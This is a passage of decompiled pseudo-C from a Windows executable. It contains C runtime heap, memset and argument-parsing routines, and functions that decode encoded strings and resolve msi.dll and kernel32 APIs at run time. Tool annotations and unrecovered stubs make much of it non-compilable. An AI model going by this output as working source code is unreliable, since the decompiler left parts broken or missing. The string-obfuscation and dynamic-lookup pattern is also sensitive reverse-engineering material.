  sub_4298c0(&byte_45bd70, sub_40109b);
  sub_4298c0(&byte_45bd7c, sub_40111d);
  sub_4298c0(&byte_45bd48, sub_401055);
  sub_4298c0(&byte_45bd40, sub_401122);
  sub_4298c0(&byte_45bd54, sub_40102d);
  sub_4298c0(&byte_45bd68, sub_4010d2);
  sub_4298c0(&byte_45bd6c, sub_40112c);
  sub_4298c0(&byte_45bd5c, sub_4010f0);
  sub_4298c0(&byte_45bd2c, sub_40100a);
  sub_4298c0(&byte_45bd50, sub_4010ff);
  sub_4298c0(&byte_45bd80, sub_401037);
  sub_4298c0(&byte_45bd4c, sub_401087);
  sub_401113(0x19a82b6b, var_14,&byte_43f6e8);
  sub_401113(0x5245c887, var_C,&byte_43f6f8);
  module = LoadLibraryA(var_14[1]);
  if (module != 0) {
    procedure_address = GetProcAddress(module, var_C[1] + 1);
    dword_45bcf0[0] = procedure_address;
    procedure_address2 = GetProcAddress(module, var_C[1]);
    dword_45bcf4[0] = procedure_address2;
  }
  else {
    // never ran
    procedure_address2 = dword_45bcf4[0];
    v1 = 0;
  }
  if (dword_45bcf0[0] == 0 || procedure_address2 == 0) {
    // never ran
    v1 = 0;
  }
  sub_4298c0(&dword_45bcf0, sub_401019);
  sub_4298c0(&dword_45bcf4, sub_4010b9);
  return sub_42a090() != 0 ? 0 : v1;
}


int __cdecl sub_403650(int a1, int a2, int a3)
{
  int v1;
  int v2;

  if (*(int *)a1 != 0) {
    return 0;
  }
  v1 = sub_403680(a2);
  if (v1 == 0) {
    // never ran
    return GetLastError();
  }
  v2 = sub_403670(v1, a3);
  *(int *)a1 = v2;
  if (v2 != 0) {
    return 0;
  }
  return GetLastError();
}

// 0x3660 not written: a call through an address, with a stack whose size is computed


int __cdecl sub_403670(int a1, int a2)
{

  return GetProcAddress(a1, a2);
}


int __cdecl sub_403680(int a1)
{

  return LoadLibraryA(a1);
}


int __cdecl sub_403690(void)
{
  int v1;
  int var_1010 [2];
  _BYTE var_1008 [4096];

  var_1010[0] = 1;
  var_1010[1] = (int)".manifest";
  v1 = sub_403660();
  if (v1 > -1) {
    // never ran
    return 1;
  }
  if (v1 != -0x7ff8fffe) {
    // never ran
    sub_401113(0x5a6805e2, var_1010,&byte_43f360);
    sub_40e795(var_1008, 4096, 4095, var_1010[1], v1);
    MessageBoxA(0, var_1008,"Error", 0);
    return 0;
  }
  sub_401113(0x68203241, var_1010,&byte_43f2b8);
  MessageBoxA(0, var_1010[1],"Error", 0);
  return 0;
}


int __cdecl sub_4036a0(void)
{

  return CreateThread(0, 0, sub_4010c8, 0, 0, 0);
}


int __cdecl sub_407fb0(int a1, int a2, int a3)
{
  int v1;
  int v2;

  if (*(int *)a1 != 0) {
    return 0;
  }
  v1 = sub_408e00(a2);
  if (v1 == 0) {
    // never ran
    return GetLastError();
  }
  v2 = sub_408df0(v1, a3);
  *(int *)a1 = v2;
  if (v2 != 0) {
    return 0;
  }
  return GetLastError();
}


int __cdecl sub_408df0(int a1, int a2)
{

  return GetProcAddress(a1, a2);
}


int __cdecl sub_408e00(int a1)
{

  return LoadLibraryA(a1);
}


int __cdecl sub_408e10(void)
{
  int v1;
  int v2;
  int v3;
  int error_code;
  int v5;
  int v6;
  int v7;
  int error_code2;
  int v9;
  int v10;
  int v11;
  int error_code3;
  int v13;
  int v14;
  int v15;
  int var_14 [2];
  int var_C [2];

  var_14[0] = 1;
  var_14[1] = (int)"msi.dll";
  var_C[0] = 1;
  var_C[1] = (int)"MsiDatabaseOpenViewA";
  sub_401113(0x263a47dc, var_14,&byte_43f8a0);
  sub_401113(0x3f637bd3, var_C,&byte_43f8b0);
  v1 = var_C[1];
  if (dword_45be50 == 0) {
    v2 = sub_408e00(var_14[1]);
    if (v2 != 0) {
      v3 = sub_408df0(v2, v1);
      dword_45be50 = v3;
      if (v3 != 0) {
        goto LABEL_408232;
      }
    }
    error_code = GetLastError();
    if (error_code != 0) {
      return error_code;
    }
  }
LABEL_408232:
  sub_401113(0x48efe469, var_C,&byte_43f8c4);
  v5 = var_C[1];
  if (dword_45be54 == 0) {
    v6 = sub_408e00(var_14[1]);
    if (v6 != 0) {
      v7 = sub_408df0(v6, v5);
      dword_45be54 = v7;
      if (v7 != 0) {
        goto LABEL_408282;
      }
    }
    error_code2 = GetLastError();
    if (error_code2 != 0) {
      return error_code2;
    }
  }
LABEL_408282:
  sub_401113(0x3505eba4, var_C,&byte_43f8e0);
  v9 = var_C[1];
  if (dword_45be58 == 0) {
    v10 = sub_408e00(var_14[1]);
    if (v10 != 0) {
      v11 = sub_408df0(v10, v9);
      dword_45be58 = v11;
      if (v11 != 0) {
        goto LABEL_4082d2;
      }
    }
    error_code3 = GetLastError();
    if (error_code3 != 0) {
      return error_code3;
    }
  }
LABEL_4082d2:
  sub_401113(-0x1d0857d3, var_C,&byte_43f8f0);
  v13 = sub_407fb0(&byte_45be5c, var_14[1], var_C[1]);
  if (v13 != 0) {
    return v13;
  }
  sub_401113(-0x7636e851, var_C,&byte_43f904);
  v14 = sub_407fb0(&byte_45be60, var_14[1], var_C[1]);
  if (v14 != 0) {
    return v14;
  }
  sub_401113(-0x6d7ce186, var_C,&byte_43f918);
  v15 = sub_407fb0(&byte_45be64, var_14[1], var_C[1]);
  if (v15 != 0) {
    return v15;
  }
  sub_401113(-0x57ed7879, var_C,&byte_43f934);
  return sub_407fb0(&dword_45be68, var_14[1], var_C[1]);
}

// 0x8e20 not written: a call through an address, with a stack whose size is computed


int __cdecl sub_40e5a0(int a1, int a2, int a3, int a4)
{
  int v1;
  int v2;
  int v3;
  unsigned __int16 v4;
  int v5;
  unsigned __int16 v6;
  int v7;
  int v8;

  if (a4 != 0) {
    if (a1 == 0) {
      goto LABEL_40e5dd;
    }
  }
  else {
    // never ran
    if (a1 == 0) {
      if (a2 != a1) {
        goto LABEL_40e5dd;
      }
      return 0;
    }
  }
  if (a2 != 0) {
    if (a4 == 0) {
      // never ran
      *(_WORD *)a1 = 0;
      return 0;
    }
    if (a3 != 0) {
      if (a4 != -1) {
        v1 = a3 - a1;
        v2 = a1;
        v3 = a2;
        while (true) {
          v4 = *(_WORD *)(v1 + v2);
          *(_WORD *)v2 = v4;
          v2 += 2;
          if (v4 == 0) {
            break;
          }
          v3--;
          if (v3 == 0) {
            goto LABEL_40e629;
          }
          a4--;
          if (a4 == 0) {
            goto LABEL_40e629;
          }
        }
LABEL_40e629:
        if (a4 == 0) {
          // never ran
          *(_WORD *)v2 = 0;
        }
      }
      else {
        v5 = a1 - a3;
        for (v3 = a2; v3 != 0; v3--) {
          // never ran
          v6 = *(_WORD *)a3;
          *(_WORD *)(v5 + a3) = v6;
          if (v6 == 0) {
            break;
          }
          a3 += 2;
        }
      }
      if (v3 != 0) {
        return 0;
      }
      if (a4 != -1) {
        // never ran
        *(_WORD *)a1 = 0;
        v7 = sub_40f63d();
        v8 = 34;
        *(int *)v7 = v8;
        sub_40f58e();
        return (unsigned __int8)v8;
      }
      *(_WORD *)(a1 + a2 * 2 - 2) = 0;
      return 80;
    }
    *(_WORD *)a1 = 0;
  }
LABEL_40e5dd:
  v7 = sub_40f63d();
  v8 = 22;
  *(int *)v7 = v8;
  sub_40f58e();
  return (unsigned __int8)v8;
}


void __cdecl sub_40e65e(int a1)
{
  int v1;
  int v2;
  int error_code;
  int v4;

  if (a1 == 0) {
    return;
  }
  v1 = HeapFree(dword_45be80, 0, a1);
  if (v1 != 0) {
    return;
  }
  v2 = sub_40f63d();
  error_code = GetLastError();
  v4 = sub_40f696(error_code);
  *(int *)v2 = v4;
  return;
}


int __cdecl sub_40e696(int a1, unsigned int a2)
{
  int v1;
  int v2;
  int v3;
  int error_code;
  int v5;
  int v6;
  int error_code2;
  int v8;
  int v9;

  if (a1 == 0) {
    // never ran
    return sub_40efb1(a2);
  }
  if (a2 != 0) {
    while (a2 < 0xffffffe1U) {
      if (a2 == 0) {
        // never ran
        a2 = 1;
      }
      v1 = HeapReAlloc(dword_45be80, 0, a1, a2);
      if (v1 == 0) {
        // never ran
        if (dword_45be88 != 0) {
          v2 = sub_40f783(a2);
          if (v2 != 0) {
            continue;
          }
          v3 = sub_40f63d();
          error_code = GetLastError();
          v5 = sub_40f696(error_code);
          *(int *)v3 = v5;
          v1 = 0;
          return v1;
        }
        v6 = sub_40f63d();
        error_code2 = GetLastError();
        v8 = sub_40f696(error_code2);
        *(int *)v6 = v8;
      }
      return v1;
    }
    sub_40f783(a2);
    v9 = sub_40f63d();
    *(int *)v9 = 12;
    v1 = 0;
    return v1;
  }
  sub_40e65e(a1);
  return 0;
}


void __cdecl sub_40e8e4(void)
{
  int in_RCX;
  int v1;
  int v2;
  int v3;
  int unaff_RBX;
  int unaff_RSI;
  int unaff_RDI;
  int in_stack_fffffcd8;
  int unaff_RBP;
  int in_stack_0;

  if (in_RCX == dword_45a210) {
    return;
  }
  v1 = IsProcessorFeaturePresent(23);
  if (v1 != 0) {
    // never ran
    __fastfail(2);
  }
  dword_45bf90 = v1;
  dword_45bf8c = v2;
  dword_45bf88 = v3;
  dword_45bf84 = unaff_RBX;
  dword_45bf80 = unaff_RSI;
  dword_45bf7c = unaff_RDI;
  asm_mov();
  !asm_mov();
  asm_mov();
  !asm_mov();
  asm_mov();
  !asm_mov();
  asm_mov();
  !asm_mov();
  asm_mov();
  !asm_mov();
  asm_mov();
  !asm_mov();
  asm_pushfd();
  !asm_pushfd();
  dword_45bfa0 = in_stack_fffffcd8;
  dword_45bf94 = unaff_RBP;
  dword_45bf98 = in_stack_0;
  dword_45bfa4 = 0 + 4;
  dword_45bee0 = 65537;
  dword_45be9c = in_stack_0;
  dword_45be90 = -0x3ffffbf7;
  dword_45be94 = 1;
  dword_45bea0 = 1;
  dword_45bea4 = 2;
  sub_410ab6(&off_442a8c);
  return;
}


void __cdecl sub_40e900(void)
{
  int in_RCX;
  unsigned int v1;
  unsigned int in_RAX;
  unsigned int v2;
  int v3;
  int v4;
  int var_54 [21];
  int local_res0;

  var_54[20] = in_RCX;
  v1 = (unsigned int)&local_res0 - in_RAX & (unsigned int)((unsigned int)&local_res0 < in_RAX) - 1;
  v2 = (int)var_54 + 0x50 & 0xfffff000U;
  while (v1 < v2) {
    v3 = (int)(unsigned int)_alloca(160);
    v2 = v3 + 80;
  }
  v4 = local_res0;
  *(int *)v1 = v4;
  UNRECOVERED(v4);
}

// 0xe930 not written: it jumps to an address that is computed


int __cdecl sub_40efb1(unsigned int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;

  if (a1 > 0xffffffe0U) {
    sub_40f783(a1);
    v1 = sub_40f63d();
    *(int *)v1 = 12;
    return 0;
  }
  while (true) {
    v2 = dword_45be80;
    if (v2 == 0) {
      // never ran
      sub_41153a();
      sub_411597(30);
      sub_4110f4(255);
      v2 = dword_45be80;
    }
    if (a1 == 0) {
      // never ran
      v3 = 1;
    }
    else {
      v3 = a1;
    }
    v4 = HeapAlloc(v2, 0, v3);
    if (v4 == 0) {
      // never ran
      if (dword_45be88 != 0) {
        v5 = sub_40f783(a1);
        if (v5 == 0) {
          break;
        }
        continue;
      }
      v6 = sub_40f63d();
      *(int *)v6 = 12;
LABEL_40f01f:
      v7 = sub_40f63d();
      *(int *)v7 = 12;
    }
    return v4;
  }
  goto LABEL_40f01f;
}


__int64 __cdecl sub_40f1b0(unsigned int a1, unsigned __int8 a2, unsigned int a3)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  int v4;
  int v5;
  unsigned __int64 v6;
  int v7;
  __int64 v8;
  int v9;
  unsigned int v10;
  unsigned int v11;
  unsigned int v12;
  int v13;
  unsigned int v14;
  unsigned int v15;
  int v16;
  unsigned int v17;
  unsigned int v18;
  unsigned int v19;
  int v20;
  int v21;
  unsigned int count;
  unsigned int index;
  int v24;
  unsigned int v25;
  int v26;
  int v27;
  unsigned int count2;
  unsigned int index2;

  if (a3 == 0) {
    // never ran
    return CONCAT44(a3, a1);
  }
  if ((dword_45c1b4[0] & 2) == 0) {
    if ((int)a3 < 128 || (dword_45a398 & 2) == 0) {
      if (a3 < 4) {
        v1 = a1;
      }
      else {
        v2 = -a1 & 3;
        if (v2 == 0) {
          v1 = a1;
        }
        else {
          // never ran
          v3 = 0;
          while (true) {
            if (v3 >= v2) {
              a3 -= v2;
              v1 = a1 + v3;
              break;
            }
            *(_BYTE *)(a1 + v3) = a2;
            v3++;
          }
        }
        v4 = (int)a3 & 3;
        v5 = (int)(a3 >> 2);
        if (v5 != 0) {
          __stosd(v1,(unsigned int)a2 * 0x1010101, v5);
          if (v4 == 0) {
            return CONCAT44((unsigned int)v4, a1);
          }
          v1 += v5 * 4;
        }
        a3 = v4;
      }
      do {
        *(_BYTE *)v1 = a2;
        a3--;
        v1++;
      } while (a3 != 0);
      return CONCAT44(a3, a1);
    }
    if (a2 != 0) {
      // never ran
      v6 = (unsigned __int64)a2 << 8 | (unsigned __int64)a2;
      v7 = (int)(v6 << 16 | v6);
      v8 = CONCAT44((unsigned int)v7,(unsigned int)v7);
    }
    else {
      // never ran
      v8 = 0;
    }
    v9 = (int)a1 & 0xf;
    if (v9 != 0) {
      // never ran
      v10 = -(unsigned int)v9 + 16;
      v11 = v10 & 3;
      v12 = 0;
      while (true) {
        v13 = (int)a1 + (int)v12;
        if (v12 >= v11) {
          break;
        }
        *(_BYTE *)(a1 + v12) = a2;
        v12++;
      }
      v14 = v10 >> 2;
      v15 = 0;
      while (true) {
        if (v15 >= v14) {
          a3 -= v10;
          v16 = v13 + v15 * 4;
          break;
        }
        *(int *)(v13 + v15 * 4) = (int)v8;
        v15++;
      }
    }
    else {
      v16 = a1;
    }
    v17 = a3 & 0x7f;
    v18 = a3 >> 7;
    v19 = 0;
    while (true) {
      // never ran
      v20 = v16 + (int)v19 * 128;
      if (v19 >= v18) {
        break;
      }
      v21 = v16 + (int)v19 * 128;
      *(__int64 *)v21 = v8;
      *(__int64 *)(v21 + 8) = v8;
      *(__int64 *)(v21 + 16) = v8;
      *(__int64 *)(v21 + 24) = v8;
      *(__int64 *)(v21 + 32) = v8;
      *(__int64 *)(v21 + 40) = v8;
      *(__int64 *)(v21 + 48) = v8;
      *(__int64 *)(v21 + 56) = v8;
      *(__int64 *)(v21 + 64) = v8;
      *(__int64 *)(v21 + 72) = v8;
      *(__int64 *)(v21 + 80) = v8;
      *(__int64 *)(v21 + 88) = v8;
      *(__int64 *)(v21 + 96) = v8;
      *(__int64 *)(v21 + 104) = v8;
      *(__int64 *)(v21 + 112) = v8;
      *(__int64 *)(v21 + 120) = v8;
      v19++;
    }
    if (v17 == 0) {
      // never ran
      return CONCAT44(v17, a1);
    }
    count = v17 >> 4;
    for (index = 0; index < count; index++) {
      // never ran
      v24 = v20 + (int)index * 16;
      *(__int64 *)v24 = v8;
      *(__int64 *)(v24 + 8) = v8;
    }
    v25 = a3 & 0xf;
    if (v25 == 0) {
      // never ran
      return CONCAT44(v25, a1);
    }
    v26 = v20 + index * 16;
    for (v27 = v25 >> 2; v27 != 0; v27--) {
      // never ran
      *(int *)v26 = (int)v8;
      v26 += 4;
    }
    count2 = a3 & 3;
    for (index2 = 0; index2 < count2; index2++) {
      // never ran
      *(_BYTE *)(v26 + index2) = a2;
    }
    return CONCAT44((unsigned int)v27, a1);
  }
  memset(a1,(unsigned int)a2, a3);
  return CONCAT44(a3, a1);
}

// 0xf240 not written: a function that opens the stack and does not come back after its call


int __cdecl sub_40f556(int a1)
{

  dword_45be7c = a1;
  return a1;
}


int __cdecl sub_40f71b(void)
{
  int heap;

  heap = GetProcessHeap();
  dword_45be80 = heap;
  return heap != 0;
}


int __cdecl sub_40f7a9(int a1)
{

  dword_45be84 = a1;
  return a1;
}


int __fastcall sub_40fd7d(int a1, int a2, int a3)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  unsigned int v6;

  *(_BYTE *)(a1 + 12) = 0;
  if (a3 != 0) {
    *(int *)a1 = *(int *)a3;
    *(int *)(a1 + 4) = *(int *)(a3 + 4);
    return a1;
  }
  v1 = sub_411c4a();
  *(int *)(a1 + 8) = v1;
  v2 = *(int *)(v1 + 108);
  *(int *)a1 = v2;
  *(int *)(a1 + 4) = *(int *)(v1 + 104);
  if (v2 != dword_45ae1c && (*(int *)(v1 + 112) & dword_45aee0) == 0) {
    // never ran
    v3 = sub_416206();
    *(int *)a1 = v3;
  }
  if (*(int *)(a1 + 4) != dword_45abbc && (*(int *)(*(int *)(a1 + 8) + 112) & dword_45aee0) == 0) {
    // never ran
    v4 = sub_416588();
    *(int *)(a1 + 4) = v4;
  }
  v5 = *(int *)(a1 + 8);
  v6 = *(_DWORD *)(v5 + 112);
  if ((v6 & 2) != 0) {
    return a1;
  }
  *(int *)(v5 + 112) = v6 | 2;
  *(_BYTE *)(a1 + 12) = 1;
  return a1;
}

// 0x11251 not written: a call to a function that is not read: 139988


int __cdecl sub_411355(void)
{
  int v1;
  int module;
  unsigned int procedure_address;
  unsigned int procedure_address2;
  unsigned int procedure_address3;
  unsigned int procedure_address4;
  unsigned int procedure_address5;
  unsigned int procedure_address6;
  unsigned int procedure_address7;
  unsigned int procedure_address8;
  unsigned int procedure_address9;
  unsigned int procedure_address10;
  unsigned int procedure_address11;
  unsigned int procedure_address12;
  unsigned int procedure_address13;
  unsigned int procedure_address14;
  unsigned int procedure_address15;
  unsigned int procedure_address16;
  unsigned int procedure_address17;
  unsigned int procedure_address18;
  unsigned int procedure_address19;
  unsigned int procedure_address20;
  unsigned int procedure_address21;
  unsigned int procedure_address22;
  unsigned int procedure_address23;
  unsigned int procedure_address24;
  unsigned int procedure_address25;
  unsigned int procedure_address26;
  unsigned int procedure_address27;
  unsigned int procedure_address28;
  unsigned int procedure_address29;
  unsigned int procedure_address30;
  unsigned int procedure_address31;
  unsigned int procedure_address32;
  unsigned int procedure_address33;
  int v36;

  v1 = EncodePointer(0);
  sub_40f7a9(v1);
  sub_40f556(v1);
  sub_41776a(v1);
  sub_417796(v1);
  sub_417580();
  sub_417ca3(v1);
  module = GetModuleHandleW(&byte_4435c8);
  procedure_address = GetProcAddress(module,"FlsAlloc");
  dword_45e020 = procedure_address ^ dword_45a210;
  procedure_address2 = GetProcAddress(module,"FlsFree");
  dword_45e024 = procedure_address2 ^ dword_45a210;
  procedure_address3 = GetProcAddress(module,"FlsGetValue");
  dword_45e028 = procedure_address3 ^ dword_45a210;
  procedure_address4 = GetProcAddress(module,"FlsSetValue");
  dword_45e02c = procedure_address4 ^ dword_45a210;
  procedure_address5 = GetProcAddress(module,"InitializeCriticalSectionEx");
  dword_45e030 = procedure_address5 ^ dword_45a210;
  procedure_address6 = GetProcAddress(module,"CreateEventExW");
  dword_45e034 = procedure_address6 ^ dword_45a210;
  procedure_address7 = GetProcAddress(module,"CreateSemaphoreExW");
  dword_45e038 = procedure_address7 ^ dword_45a210;
  procedure_address8 = GetProcAddress(module,"SetThreadStackGuarantee");
  dword_45e03c = procedure_address8 ^ dword_45a210;
  procedure_address9 = GetProcAddress(module,"CreateThreadpoolTimer");
  dword_45e040 = procedure_address9 ^ dword_45a210;
  procedure_address10 = GetProcAddress(module,"SetThreadpoolTimer");
  dword_45e044 = procedure_address10 ^ dword_45a210;
  procedure_address11 = GetProcAddress(module,"WaitForThreadpoolTimerCallbacks");
  dword_45e048 = procedure_address11 ^ dword_45a210;
  procedure_address12 = GetProcAddress(module,"CloseThreadpoolTimer");
  dword_45e04c = procedure_address12 ^ dword_45a210;
  procedure_address13 = GetProcAddress(module,"CreateThreadpoolWait");
  dword_45e050 = procedure_address13 ^ dword_45a210;
  procedure_address14 = GetProcAddress(module,"SetThreadpoolWait");
  dword_45e054 = procedure_address14 ^ dword_45a210;
  procedure_address15 = GetProcAddress(module,"CloseThreadpoolWait");
  dword_45e058 = procedure_address15 ^ dword_45a210;
  procedure_address16 = GetProcAddress(module,"FlushProcessWriteBuffers");
  dword_45e05c = procedure_address16 ^ dword_45a210;
  procedure_address17 = GetProcAddress(module,"FreeLibraryWhenCallbackReturns");
  dword_45e060 = procedure_address17 ^ dword_45a210;
  procedure_address18 = GetProcAddress(module,"GetCurrentProcessorNumber");
  dword_45e064 = procedure_address18 ^ dword_45a210;
  procedure_address19 = GetProcAddress(module,"GetLogicalProcessorInformation");
  dword_45e068 = procedure_address19 ^ dword_45a210;
  procedure_address20 = GetProcAddress(module,"CreateSymbolicLinkW");
  dword_45e06c = procedure_address20 ^ dword_45a210;
  procedure_address21 = GetProcAddress(module,"SetDefaultDllDirectories");
  dword_45e070 = procedure_address21 ^ dword_45a210;
  procedure_address22 = GetProcAddress(module,"EnumSystemLocalesEx");
  dword_45e078 = procedure_address22 ^ dword_45a210;
  procedure_address23 = GetProcAddress(module,"CompareStringEx");
  dword_45e074 = procedure_address23 ^ dword_45a210;
  procedure_address24 = GetProcAddress(module,"GetDateFormatEx");
  dword_45e07c = procedure_address24 ^ dword_45a210;
  procedure_address25 = GetProcAddress(module,"GetLocaleInfoEx");
  dword_45e080 = procedure_address25 ^ dword_45a210;
  procedure_address26 = GetProcAddress(module,"GetTimeFormatEx");
  dword_45e084 = procedure_address26 ^ dword_45a210;
  procedure_address27 = GetProcAddress(module,"GetUserDefaultLocaleName");
  dword_45e088 = procedure_address27 ^ dword_45a210;
  procedure_address28 = GetProcAddress(module,"IsValidLocaleName");
  dword_45e08c = procedure_address28 ^ dword_45a210;
  procedure_address29 = GetProcAddress(module,"LCMapStringEx");
  dword_45e090 = procedure_address29 ^ dword_45a210;
  procedure_address30 = GetProcAddress(module,"GetCurrentPackageId");
  dword_45e094 = procedure_address30 ^ dword_45a210;
  procedure_address31 = GetProcAddress(module,"GetTickCount64");
  dword_45e098 = procedure_address31 ^ dword_45a210;
  procedure_address32 = GetProcAddress(module,"GetFileInformationByHandleExW");
  dword_45e09c = procedure_address32 ^ dword_45a210;
  procedure_address33 = GetProcAddress(module,"SetFileInformationByHandleW");
  v36 = (int)procedure_address33 ^ dword_45a210;
  dword_45e0a0 = v36;
  return v36;
}


int __cdecl sub_41138d(unsigned int a1, unsigned int a2)
{
  unsigned int v1;
  unsigned int v2;
  unsigned int v3;
  int v4;

  v1 = a2 - a1 + 3 >> 2;
  v2 = (unsigned int)(a2 < a1) - 1 & v1;
  if (v2 == 0) {
    return v1;
  }
  v3 = 0;
  do {
    v4 = *(int *)(a1 + v3 * 4);
    if (v4 != 0) {
      v4 = (int)(*(code *)*(int *)(a1 + v3 * 4))();
    }
    v3++;
  } while (v3 < v2);
  return v4;
}


int __cdecl sub_4113c3(unsigned int a1, unsigned int a2)
{
  int v1;
  int v2;

  v1 = 0;
  while (a1 < a2 && v1 == 0) {
    v2 = *(int *)a1;
    if (v2 != 0) {
      v1 = (int)(*(code *)v2)();
    }
    a1 += 4;
  }
  return v1;
}


int __cdecl sub_4113e5(void)
{

  return sub_412eec(8);
}


int __cdecl sub_4113ee(void)
{

  return sub_413076(8);
}


int __cdecl sub_411c4a(void)
{
  int v1;

  v1 = sub_411c62();
  if (v1 != 0) {
    return v1;
  }
  sub_411217(16);
  return v1;
}


int __cdecl sub_411c62(void)
{
  int v1;
  int v2;
  int v3;
  int thread_id;

  v1 = GetLastError();
  v2 = sub_412768(dword_45a39c);
  if (v2 == 0) {
    // never ran
    v2 = sub_417059(1, 956);
    if (v2 != 0) {
      v3 = sub_412787(dword_45a39c, v2);
      if (v3 == 0) {
        sub_40e65e(v2);
        v2 = 0;
      }
      else {
        sub_411cd1(v2, 0);
        thread_id = GetCurrentThreadId();
        *(int *)(v2 + 4) = -1;
        *(int *)v2 = thread_id;
      }
    }
  }
  SetLastError(v1);
  return v2;
}


int __cdecl sub_411cd1(int a1, int a2)
{
  int v1;

  // right only while nothing it calls raises an exception: what it does then is not written
  *(int *)(a1 + 92) = (int)&byte_443528;
  *(int *)(a1 + 8) = 0;
  *(int *)(a1 + 20) = 1;
  *(int *)(a1 + 112) = 1;
  *(_WORD *)(a1 + 184) = 67;
  *(_WORD *)(a1 + 446) = 67;
  *(int *)(a1 + 104) = (int)&byte_45a998;
  *(int *)(a1 + 952) = 0;
  sub_412eec(13);
  v1 = *(int *)(a1 + 104);
  _InterlockedExchangeAdd((int *)v1, 1);
  sub_411d72();
  sub_412eec(12);
  *(int *)(a1 + 108) = a2;
  if (a2 == 0) {
    *(int *)(a1 + 108) = dword_45ae1c;
  }
  sub_415f77(*(int *)(a1 + 108));
  return sub_411d7b();
}


int __cdecl sub_411d72(void)
{

  return sub_413076(13);
}


int __cdecl sub_411d7b(void)
{

  return sub_413076(12);
}


int __cdecl sub_411d84(void)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int thread_id;

  sub_411355();
  v1 = sub_41303d();
  if (v1 != 0) {
    v2 = sub_41272b(sub_411adf);
    dword_45a39c = v2;
    if (v2 != -1) {
      v3 = sub_417059(1, 956);
      if (v3 != 0) {
        v4 = sub_412787(dword_45a39c, v3);
        if (v4 != 0) {
          sub_411cd1(v3, 0);
          thread_id = GetCurrentThreadId();
          *(int *)(v3 + 4) = -1;
          *(int *)v3 = thread_id;
          return 1;
        }
      }
      sub_411dfa();
      return 0;
    }
  }
  sub_411dfa();
  return 0;
}

// 0x11e17 not written: a function that opens the stack and does not come back after its call


int __cdecl sub_4120c2(void)
{

  return sub_413076(11);
}


int __fastcall sub_41212a(int a1)
{
  int v1;
  unsigned int v2;
  unsigned int v3;
  unsigned int v4;
  int v5;
  int var_C_1;
  int var_8_1;

  var_8_1 = a1;
  var_C_1 = a1;
  if (dword_45e0ec == 0) {
    sub_4162d1();
  }
  byte_45ca24 = 0;
  GetModuleFileNameA(0,&byte_45c920, 260);
  v1 = dword_45e0f4;
  dword_45c1d0 = (int)&byte_45c920;
  if (v1 == 0 || *(_BYTE *)v1 == 0) {
    // never ran
    v1 = (int)&byte_45c920;
  }
  sub_4121dd(v1, 0, 0,&var_8_1,&var_C_1);
  v2 = (unsigned int)var_8_1;
  if (v2 <= 0x3ffffffe) {
    v3 = (unsigned int)var_C_1;
    if (v3 <= 0xfffffffeU) {
      v4 = v3 + v2 * 4;
      if (v4 >= v3) {
        v5 = sub_4170a1(v4);
        if (v5 != 0) {
          sub_4121dd(v1, v5, v5 + v2 * 4,&var_8_1,&var_C_1);
          dword_45c1c0 = v5;
          dword_45c1bc = var_8_1 - 1;
          return 0;
        }
      }
    }
  }
  return -1;
}


int __cdecl sub_4121dd(int a1, int a2, int a3, int a4, int a5)
{
  unsigned __int8 v1;
  unsigned __int8 v2;
  int v3;
  int v4;
  unsigned __int8 v5;
  unsigned int v6;
  unsigned __int8 v7;
  int v8;
  char v9;
  int v10;

  *(int *)a5 = 0;
  *(int *)a4 = 1;
  if (a2 != 0) {
    *(int *)a2 = a3;
    a2 += 4;
  }
  v1 = 0;
  while (true) {
    if (*(_BYTE *)a1 != '"') {
      (*(int *)a5)++;
      if (a3 != 0) {
        *(_BYTE *)a3 = *(_BYTE *)a1;
        a3++;
      }
      v2 = *(_BYTE *)a1;
      v3 = a1 + 1;
      v4 = sub_4184ec((unsigned int)v2);
      if (v4 != 0) {
        // never ran
        (*(int *)a5)++;
        if (a3 != 0) {
          *(_BYTE *)a3 = *(_BYTE *)v3;
          a3++;
        }
        v3 = a1 + 2;
      }
      if (v2 == 0) {
        a1 = v3 - 1;
        goto LABEL_41226e;
      }
      a1 = v3;
    }
    else {
      a1++;
      v1 = v1 == 0;
      v2 = 34;
    }
    if (v1 == 0) {
      v1 = 0;
      if (v2 == ' ' || v2 == 9) {
        break;
      }
    }
  }
  if (a3 != 0) {
    // never ran
    *(_BYTE *)(a3 - 1) = 0;
  }
LABEL_41226e:
  v5 = 0;
  while (*(_BYTE *)a1 != 0) {
    // never ran
    while (*(_BYTE *)a1 == ' ' || *(_BYTE *)a1 == 9) {
      a1++;
    }
    if (*(_BYTE *)a1 == 0) {
      break;
    }
    if (a2 != 0) {
      *(int *)a2 = a3;
      a2 += 4;
    }
    (*(int *)a4)++;
    while (true) {
      for (v6 = 0; *(_BYTE *)(a1 + v6) == '\\'; v6++) {
      }
      a1 += (int)v6;
      if (*(_BYTE *)a1 != '"') {
        v7 = 1;
      }
      else {
        if ((v6 & 1) != 0) {
          v7 = 1;
        }
        else {
          if (v5 != 0) {
            v8 = a1 + 1;
            if (*(_BYTE *)v8 == '"') {
              a1 = v8;
              v7 = 1;
              goto LABEL_4122dc;
            }
          }
          v5 = v5 == 0;
          v7 = 0;
        }
LABEL_4122dc:
        v6 >>= 1;
      }
      while (v6 != 0) {
        if (a3 != 0) {
          *(_BYTE *)a3 = '\\';
          a3++;
        }
        (*(int *)a5)++;
        v6--;
      }
      v9 = *(char *)a1;
      if (v9 == 0 || v5 == 0 && (v9 == ' ' || v9 == 9)) {
        break;
      }
      if (v7 != 0) {
        v10 = sub_4184ec((int)v9);
        if (a3 == 0) {
          if (v10 != 0) {
            (*(int *)a5)++;
            a1++;
          }
        }
        else {
          if (v10 != 0) {
            *(_BYTE *)a3 = *(_BYTE *)a1;
            (*(int *)a5)++;
            a1++;
            a3++;
          }
          *(_BYTE *)a3 = *(_BYTE *)a1;
          a3++;
        }
        (*(int *)a5)++;
      }
      a1++;
    }
    if (a3 != 0) {
      *(_BYTE *)a3 = 0;
      a3++;
    }
    (*(int *)a5)++;
  }
  if (a2 != 0) {
    *(int *)a2 = 0;
  }
  (*(int *)a4)++;
  return a4;
}


int __cdecl sub_412359(void)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;

  if (dword_45e0ec == 0) {
    // never ran
    sub_4162d1();
  }
  v1 = dword_45be74;
  if (v1 != 0) {
    v2 = 0;
    while (*(_BYTE *)v1 != 0) {
